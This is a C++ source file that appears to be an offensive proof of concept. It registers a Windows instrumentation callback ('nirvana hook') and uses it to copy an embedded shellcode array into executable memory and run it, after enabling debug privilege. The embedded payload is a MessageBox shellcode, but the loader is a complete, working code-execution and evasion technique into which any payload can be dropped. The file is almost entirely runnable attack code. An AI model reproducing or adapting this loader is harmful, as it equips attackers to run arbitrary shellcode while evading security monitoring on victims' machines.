// idk why they call instrumentaion callbacks "nirvana hooks" lol
// basically kernel saves our func within EPROCESS, upon returning from syscall to user mode
// the thread jumps and hijacks to run our function isnetad of returning to where it lefts off 
// SOOO kernel hijacks the thread for us 

#include <iostream>
#include <Windows.h>
#include <stdio.h>
#include <winnt.h>
#include <cstdint>

#pragma comment(linker, "/INCLUDE:CallbackHandler")


// resolve func and it sets info for the specific process
// running process setting changing - classes changes settings
typedef NTSTATUS(NTAPI* pfNtSetInformationProcess)( // our func for registering a callback
	HANDLE ProcessHandle,
	ULONG ProcessInformationClass,
	PVOID ProcessInformation,
	ULONG ProcessInformationLength
);


typedef struct _PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION {
	ULONG Version;
	ULONG Reserved;
	PVOID Callback;
} PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION, *PPROCESS_INFORMATION_CALLBACK_INFORMATION;


extern "C" void InstrumentationBridge();
extern "C" void CallbackHandler(uintptr_t retAddr, uintptr_t Status);

// avoid infinite recursion, using local thread - payload and what asm calls
thread_local bool CallBack_g = false;
static bool g_ThreadExecuted = false;

unsigned char buf[] =
"\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xcc\x00\x00\x00\x41"
"\x51\x41\x50\x52\x48\x31\xd2\x51\x56\x65\x48\x8b\x52\x60"
"\x48\x8b\x52\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x41\xb9"
"\xea\xe4\x42\x27\x48\x0f\xb7\x4a\x48\x48\x31\xc0\xac\x3c"
"\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed"
"\x52\x41\x51\x48\x8b\x52\x20\x8b\x42\x3c\x48\x01\xd0\x66"
"\x81\x78\x18\x0b\x02\x0f\x85\x6f\x00\x00\x00\x8b\x80\x88"
"\x00\x00\x00\x48\x85\xc0\x74\x64\x48\x01\xd0\x50\x44\x8b"
"\x40\x20\x49\x01\xd0\x8b\x48\x18\xe3\x53\x48\xff\xc9\x44"
"\x8b\x4c\x24\x08\x41\x8b\x34\x88\x48\x01\xd6\x48\x31\xc0"
"\x41\xc1\xc9\x0d\xac\x41\x01\xc1\x38\xe0\x75\xf1\x45\x39"
"\xd1\x75\xdb\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b"
"\x0c\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48"
"\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41"
"\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48"
"\x8b\x12\xe9\x4b\xff\xff\xff\x5d\xe8\x0b\x00\x00\x00\x75"
"\x73\x65\x72\x33\x32\x2e\x64\x6c\x6c\x00\x59\x41\xba\x45"
"\xf8\xcd\xb5\xff\xd5\x49\xc7\xc1\x00\x00\x00\x00\xe8\x23"
"\x00\x00\x00\x41\x72\x65\x20\x79\x6f\x75\x27\x72\x65\x20"
"\x72\x65\x61\x64\x79\x20\x74\x6f\x20\x62\x65\x20\x75\x6e"
"\x70\x6c\x75\x67\x67\x65\x64\x20\x3f\x00\x5a\xe8\x09\x00"
"\x00\x00\x51\x55\x45\x53\x54\x49\x4f\x4e\x00\x41\x58\x48"
"\x31\xc9\x41\xba\x8d\xef\x0c\x79\xff\xd5\xbb\x65\x61\x80"
"\xc4\x41\xba\x2b\xd9\x13\x58\xff\xd5\x48\x83\xc4\x28\x3c"
"\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb\x06\xdd\x75\x76\x6a"
"\x00\x59\x41\x89\xda\xff\xd5";


extern "C" void CallbackHandler(uintptr_t retAddr, uintptr_t Status) {

	if (CallBack_g == true) {
		return;
	}
	// mark that we are handling the callback
	CallBack_g = true;

	
	// only once
	if (!g_ThreadExecuted) {
		g_ThreadExecuted = true;

		LPVOID pShellcode = VirtualAlloc(NULL, sizeof(buf), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
		if (pShellcode) {
			memcpy(pShellcode, buf, sizeof(buf));
			((void(*)())pShellcode)();
			printf("[+] payload returned successfully \n");
		}
	}

	// resume back
	CallBack_g = false;
	return;

}

BOOL InstrumentationCallback() {

	NTSTATUS Status = NULL;

	HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
	pfNtSetInformationProcess NtSetInformationProcess = (pfNtSetInformationProcess)GetProcAddress(hNtdll, "NtSetInformationProcess");
	if (!NtSetInformationProcess) {
		printf("[!] NtSetInformationProcess failed with error %d \n", GetLastError());
		return FALSE;
	}


	PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION hInfo = { 0 };
	hInfo.Version = 0; // 0 for x64
	hInfo.Reserved = 0;
	hInfo.Callback = (PVOID)&InstrumentationBridge; // your registered callback - interceptor


	// now setting for the thread that running
	Status = NtSetInformationProcess(GetCurrentProcess(), 0x28, &hInfo, sizeof(hInfo));
	if (Status != 0) {
		printf("[!] NtSetInformationProcess failed with error 0x%X \n", Status);
		return FALSE;
	}

	return TRUE;
}



BOOL Privileges() {

	HANDLE hProcess = GetCurrentProcess();
	HANDLE hToken = NULL;
	LUID luid;
	TOKEN_PRIVILEGES TokenPriv = { 0 };

	// open current process token 
	if (!OpenProcessToken(hProcess, TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
		CloseHandle(hToken);
		printf("[!] OpenProcessToken failed with error %d \n", GetLastError());
		return FALSE;
	}
	// specify privilege name 
	if (!LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid)) {
		CloseHandle(hToken);
		printf("[!] LookupPrivilegeValue failed with error %d \n", GetLastError());
		return FALSE;
	}
	
	TokenPriv.PrivilegeCount = 1;
	TokenPriv.Privileges[0].Luid = luid;
	TokenPriv.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

	if (!AdjustTokenPrivileges(hToken, FALSE, &TokenPriv, sizeof(TokenPriv), NULL, NULL)) {
		printf("[!] AdjustTokenPrivileges failed with error %d \n", GetLastError());
		CloseHandle(hToken);
		return FALSE;
	}

	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED) {
		printf("[!] The token does not have the specified privileges. Run as admin \n");
		CloseHandle(hToken);
		return FALSE;
	}

	CloseHandle(hToken);
	return TRUE;
}



int main() {

	if (!Privileges()) {
		printf("[!] You are Not admin \n");
		return 1;
	}

	printf("[#] Press <Enter> to execute ...");
	(void)getchar();

	printf("[*] Bridge Address: 0x%p\n", (void*)&InstrumentationBridge);

	if (!InstrumentationCallback()) {
		printf("[!] InstrumentationCallback failed with error %d \n", GetLastError());
		return FALSE;
	}

	printf("[+] callback registered successfully \n");
	printf("[#] Press <Enter> to trigger callback ...\n");
	(void)getchar();

	Sleep(100);


	// unregistered 
	HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
	pfNtSetInformationProcess NtSetInformationProcess = (pfNtSetInformationProcess)GetProcAddress(hNtdll, "NtSetInformationProcess");
	if (!NtSetInformationProcess) {
		printf("[!] NtSetInformationProcess failed with error %d \n", GetLastError());
		return FALSE;
	}


	PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION hInfo = { 0 };
	hInfo.Callback = NULL;
	NtSetInformationProcess(GetCurrentProcess(), 0x28, &hInfo, sizeof(hInfo));

	return 0;
}